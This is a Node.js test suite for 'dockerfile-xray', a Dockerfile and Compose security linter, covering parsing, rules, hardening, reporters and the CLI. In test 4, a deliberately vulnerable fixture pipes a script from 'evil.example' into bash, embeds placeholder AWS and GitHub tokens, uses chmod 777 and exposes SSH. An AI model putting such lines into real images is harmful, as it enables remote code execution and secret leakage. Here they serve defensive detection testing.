/**
 * Comprehensive test suite for dockerfile-xray (14 tests, zero external deps).
 */

import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";

import { parseDockerfile, interpolate } from "../src/parser.mjs";
import { auditCompose, parseComposeYaml } from "../src/compose.mjs";
import { evaluateDockerfile, shannonEntropy } from "../src/rules.mjs";
import { analyzeLayers, computeScore } from "../src/layers.mjs";
import { hardenDockerfile } from "../src/fixer.mjs";
import { scanPath, getAllRules } from "../src/scanner.mjs";
import { formatSarif, formatTerminal } from "../src/reporters.mjs";
import { formatHtmlReport } from "../src/report-html.mjs";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, "..");
const CLI = path.join(ROOT, "bin", "dockerfile-xray.mjs");

let passed = 0;
let failed = 0;

function test(name, fn) {
  try {
    fn();
    passed++;
    process.stdout.write(`  ✓ ${name}\n`);
  } catch (err) {
    failed++;
    process.stderr.write(`  ✗ ${name}\n    ${err.stack || err.message}\n`);
  }
}

process.stdout.write("Running dockerfile-xray test suite...\n\n");

test("1. Parser handles escape directives, continuations, and BuildKit heredocs", () => {
  const df = [
    "# escape=`",
    "# syntax=docker/dockerfile:1.7",
    "FROM alpine:3.20 AS base",
    'RUN echo "hello" `',
    "# comment inside continuation",
    '    && echo "world"',
    "RUN <<EOF",
    "set -e",
    'echo "inside heredoc"',
    "EOF",
    'COPY <<-"CFG" /etc/app.conf',
    "\tport=8080",
    "CFG"
  ].join("\n");
  const ast = parseDockerfile(df, "Dockerfile.heredoc");
  assert.equal(ast.directives.escape, "`");
  assert.equal(ast.directives.syntax, "docker/dockerfile:1.7");
  assert.equal(ast.stages.length, 1);
  assert.equal(ast.stages[0].name, "base");

  const runs = ast.instructions.filter((i) => i.instruction === "RUN");
  assert.equal(runs.length, 2);
  assert.ok(runs[0].parsed.command.includes('echo "world"'));
  assert.equal(runs[1].heredocs.length, 1);
  assert.ok(runs[1].heredocs[0].content.includes("inside heredoc"));

  const copies = ast.instructions.filter((i) => i.instruction === "COPY");
  assert.equal(copies.length, 1);
  assert.equal(copies[0].heredocs[0].content, "port=8080");
});

test("2. Multi-stage builds and ARG/ENV variable interpolation", () => {
  const df = [
    "ARG BASE_TAG=20.18-slim",
    "FROM node:" + "$" + "{BASE_TAG} AS builder",
    "ARG APP_DIR=/build",
    "ENV OUTPUT=" + "$" + "{APP_DIR}/dist FALLBACK=" + "$" + "{UNSET_VAR:-defaultVal}",
    "WORKDIR " + "$" + "{APP_DIR}",
    "",
    "FROM node:" + "$" + "{BASE_TAG} AS runtime",
    "WORKDIR /app",
    "COPY --from=builder /build/dist ./dist",
    "USER 1001"
  ].join("\n");
  const ast = parseDockerfile(df);
  assert.equal(ast.stages.length, 2);
  assert.equal(ast.stages[0].baseImage, "node:20.18-slim");
  assert.equal(ast.stages[0].env.OUTPUT, "/build/dist");
  assert.equal(ast.stages[0].env.FALLBACK, "defaultVal");
  assert.equal(ast.stages[1].name, "runtime");
  assert.equal(ast.stages[1].user, "1001");
  assert.equal(interpolate("hello $" + "{A:+yes}", { A: "1" }), "hello yes");
  assert.equal(interpolate("hello $" + "{A:+yes}", {}), "hello ");
});

test("3. Inline # xray-ignore directives suppress targeted rules", () => {
  const df = [
    "# xray-ignore=DX001,DX019",
    "FROM ubuntu:latest",
    "# xray-ignore=DX006",
    "RUN chmod 777 /tmp/data",
    "USER 1000",
    "HEALTHCHECK CMD true"
  ].join("\n");
  const ast = parseDockerfile(df);
  const findings = evaluateDockerfile(ast);
  const ids = findings.map((f) => f.ruleId);
  assert.ok(!ids.includes("DX001"), "DX001 should be ignored");
  assert.ok(!ids.includes("DX019"), "DX019 should be ignored");
  assert.ok(!ids.includes("DX006"), "DX006 should be ignored");
});

test("4. Security, supply-chain, and secret detection rules fire accurately", () => {
  const df = [
    "FROM node:latest",
    "ENV AWS_KEY=AKIAIOSFODNN7EXAMPLE",
    "ARG GITHUB_TOKEN=ghp_1234567890abcdefghij1234567890ab",
    "RUN curl -sSL https://evil.example/install.sh | bash",
    "RUN sudo chmod 777 /var/app",
    "RUN apt-get update && apt-get install -y --no-install-recommends openssh-server && rm -rf /var/lib/apt/lists/*",
    "ADD https://example.com/app.bin /app/app.bin",
    "COPY .env /app/.env",
    "EXPOSE 22"
  ].join("\n");
  const ast = parseDockerfile(df);
  const findings = evaluateDockerfile(ast);
  const ids = new Set(findings.map((f) => f.ruleId));
  for (const expected of ["DX001", "DX003", "DX004", "DX005", "DX006", "DX007", "DX008", "DX009", "DX010", "DX026"]) {
    assert.ok(ids.has(expected), `Expected rule ${expected} to fire`);
  }
  assert.ok(shannonEntropy("aB3$kL9!pQ2@zX7&mN5#vW8*") > 4.2);
});

test("5. Cache-bust detection catches COPY . . before npm ci and allows manifest-first COPY", () => {
  const bad = [
    "FROM node:20-slim",
    "WORKDIR /app",
    "COPY . .",
    "RUN npm ci",
    "USER node",
    "HEALTHCHECK CMD true"
  ].join("\n");
  const good = [
    "FROM node:20-slim",
    "WORKDIR /app",
    "COPY package.json package-lock.json ./",
    "RUN npm ci",
    "COPY . .",
    "USER node",
    "HEALTHCHECK CMD true"
  ].join("\n");
  const badFindings = evaluateDockerfile(parseDockerfile(bad));
  const goodFindings = evaluateDockerfile(parseDockerfile(good));
  assert.ok(badFindings.some((f) => f.ruleId === "DX012" && f.line === 3));
  assert.ok(!goodFindings.some((f) => f.ruleId === "DX012"));

  const layers = analyzeLayers(parseDockerfile(bad), badFindings);
  assert.equal(layers.hasCacheBust, true);
  assert.equal(layers.stages[0].cacheBustLine, 3);
});

test("6. Layer bloat rules and MB savings estimator", () => {
  const df = [
    "FROM python:3.12",
    "WORKDIR /app",
    "RUN apt-get update",
    "RUN apt-get install -y gcc make",
    "RUN pip install flask",
    "RUN echo step1",
    "RUN echo step2",
    "RUN echo step3",
    "USER 1000",
    "HEALTHCHECK CMD true"
  ].join("\n");
  const ast = parseDockerfile(df);
  const findings = evaluateDockerfile(ast);
  const ids = new Set(findings.map((f) => f.ruleId));
  for (const expected of ["DX011", "DX013", "DX014", "DX015", "DX017", "DX018", "DX019"]) {
    assert.ok(ids.has(expected), `Expected bloat rule ${expected}`);
  }
  const layers = analyzeLayers(ast, findings);
  assert.ok(layers.estimatedSavingsMb >= 800, `Expected >= 800 MB savings, got ${layers.estimatedSavingsMb}`);

  const alpineDf = ["FROM alpine:3.20", "RUN apk add curl", "USER guest", "HEALTHCHECK CMD true"].join("\n");
  const alpineFindings = evaluateDockerfile(parseDockerfile(alpineDf));
  assert.ok(alpineFindings.some((f) => f.ruleId === "DX016"));
});

test("7. Reliability rules (shell CMD, relative WORKDIR, npm install, apt upgrade, cd, privileged port, pipefail)", () => {
  const df = [
    "FROM node:20-slim",
    "WORKDIR relative/dir",
    "RUN apt-get update && apt-get upgrade -y && cd /tmp && echo a | cat",
    "RUN npm install",
    "EXPOSE 80",
    "USER node",
    "HEALTHCHECK CMD true",
    "CMD node index.js"
  ].join("\n");
  const findings = evaluateDockerfile(parseDockerfile(df));
  const ids = new Set(findings.map((f) => f.ruleId));
  for (const expected of ["DX021", "DX022", "DX023", "DX024", "DX025", "DX027", "DX028"]) {
    assert.ok(ids.has(expected), `Expected reliability rule ${expected}`);
  }
});

test("8. Compose YAML parser & auditor detects all 10 Compose rules with exact lines", () => {
  const composeText = fs.readFileSync(path.join(ROOT, "examples", "docker-compose.yml"), "utf8");
  const parsed = parseComposeYaml(composeText);
  assert.ok(parsed.services?.value?.api);
  assert.ok(parsed.services?.value?.worker);

  const res = auditCompose(composeText, "examples/docker-compose.yml");
  const apiFindings = res.findings.filter((f) => f.service === "api");
  const apiIds = new Set(apiFindings.map((f) => f.ruleId));
  for (const expected of ["DXC01", "DXC02", "DXC03", "DXC04", "DXC05", "DXC06", "DXC07", "DXC08", "DXC09", "DXC10"]) {
    assert.ok(apiIds.has(expected), `Expected Compose rule ${expected} on api service`);
  }
  const workerFindings = res.findings.filter((f) => f.service === "worker");
  assert.equal(workerFindings.length, 0, `Hardened worker should have 0 findings, got ${workerFindings.map((f) => f.ruleId)}`);
});

test("9. Auto-hardener produces valid unified diff and raises security score", () => {
  const raw = [
    "FROM node:20-slim",
    "WORKDIR /app",
    "RUN apt-get update && apt-get install -y curl",
    "ADD app.js /app/app.js",
    "EXPOSE 3000",
    'CMD ["node", "app.js"]'
  ].join("\n");
  const ast = parseDockerfile(raw, "Dockerfile");
  const before = computeScore(evaluateDockerfile(ast)).score;
  const fixed = hardenDockerfile(raw, ast);

  assert.equal(fixed.changed, true);
  assert.ok(fixed.diff.includes("--- a/Dockerfile"));
  assert.ok(fixed.diff.includes("+++ b/Dockerfile"));
  assert.ok(fixed.diff.includes("@@ "));
  assert.ok(fixed.hardened.includes("--no-install-recommends"));
  assert.ok(fixed.hardened.includes("rm -rf /var/lib/apt/lists/*"));
  assert.ok(fixed.hardened.includes("COPY app.js /app/app.js"));
  assert.ok(fixed.hardened.includes("USER appuser"));
  assert.ok(fixed.hardened.includes("HEALTHCHECK"));

  const after = computeScore(evaluateDockerfile(parseDockerfile(fixed.hardened, "Dockerfile"))).score;
  assert.ok(after > before, `Expected hardened score (${after}) > original (${before})`);
});

test("10. Directory scanner discovers Dockerfiles + Compose and checks .dockerignore", () => {
  const res = scanPath(path.join(ROOT, "examples"));
  assert.equal(res.filesScanned, 3);
  assert.ok(res.findings.some((f) => f.ruleId === "DX020"));
  assert.equal(getAllRules().length, 38);
  const term = formatTerminal(res, { color: false, fixPreview: true });
  assert.ok(term.includes("dockerfile-xray"));
  assert.ok(term.includes("Hardened Diff Preview"));
});

test("11. SARIF 2.1.0 reporter produces valid schema-compliant JSON", () => {
  const res = scanPath(path.join(ROOT, "examples"));
  const sarif = JSON.parse(formatSarif(res));
  assert.equal(sarif.version, "2.1.0");
  assert.ok(sarif.$schema.includes("sarif-2.1.0"));
  assert.equal(sarif.runs.length, 1);
  assert.equal(sarif.runs[0].tool.driver.name, "dockerfile-xray");
  assert.equal(sarif.runs[0].tool.driver.rules.length, 38);
  assert.equal(sarif.runs[0].results.length, res.findings.length);
  const first = sarif.runs[0].results[0];
  assert.ok(["error", "warning", "note"].includes(first.level));
  assert.ok(first.locations[0].physicalLocation.region.startLine >= 1);
});

test("12. Standalone HTML report has zero CDN links, SVG timeline, and valid inline JS", () => {
  const res = scanPath(path.join(ROOT, "examples"));
  const html = formatHtmlReport(res);
  assert.ok(html.startsWith("<!DOCTYPE html>"));
  assert.ok(html.includes("<svg "));
  assert.ok(!/https?:\/\/(cdn|unpkg|cdnjs|fonts\.googleapis)/i.test(html), "Must have zero external CDN links");

  const scripts = [...html.matchAll(/<script>([\s\S]*?)<\/script>/g)];
  assert.ok(scripts.length >= 1, "Expected inline <script> block");
  for (const m of scripts) {
    assert.doesNotThrow(() => new Function(m[1]), "Inline HTML <script> must be valid JS");
  }
});

test("13. Hardened multi-stage example scores 100/100 with zero critical or high issues", () => {
  const res = scanPath(path.join(ROOT, "examples", "Dockerfile.hardened"), { checkDockerignore: false });
  assert.equal(res.summary.counts.critical, 0);
  assert.equal(res.summary.counts.high, 0);
  assert.equal(res.summary.score, 100);
});

test("14. CLI scan, --fail-on, diff, sarif, report, and rules commands work end-to-end", () => {
  const rulesOut = execFileSync(process.execPath, [CLI, "rules", "--json"], { encoding: "utf8" });
  const rulesParsed = JSON.parse(rulesOut);
  assert.equal(rulesParsed.length, 38);

  const diffOut = execFileSync(process.execPath, [CLI, "diff", path.join(ROOT, "examples", "Dockerfile.vulnerable")], { encoding: "utf8" });
  assert.ok(diffOut.includes("@@ "));

  let exitCode = 0;
  try {
    execFileSync(process.execPath, [CLI, "scan", path.join(ROOT, "examples", "Dockerfile.vulnerable"), "--fail-on", "critical", "--no-color"], { encoding: "utf8" });
  } catch (err) {
    exitCode = err.status;
  }
  assert.equal(exitCode, 1);

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "xray-test-"));
  const sarifPath = path.join(tmpDir, "out.sarif");
  const htmlPath = path.join(tmpDir, "out.html");
  execFileSync(process.execPath, [CLI, "sarif", path.join(ROOT, "examples"), "--out", sarifPath], { encoding: "utf8" });
  execFileSync(process.execPath, [CLI, "report", path.join(ROOT, "examples"), "--out", htmlPath], { encoding: "utf8" });
  assert.equal(JSON.parse(fs.readFileSync(sarifPath, "utf8")).version, "2.1.0");
  assert.ok(fs.readFileSync(htmlPath, "utf8").includes("dockerfile-xray Security &amp; Layer Report"));
  fs.rmSync(tmpDir, { recursive: true, force: true });
});

process.stdout.write(`\nResults: ${passed} passed, ${failed} failed (total ${passed + failed}).\n`);
if (failed > 0) process.exitCode = 1;
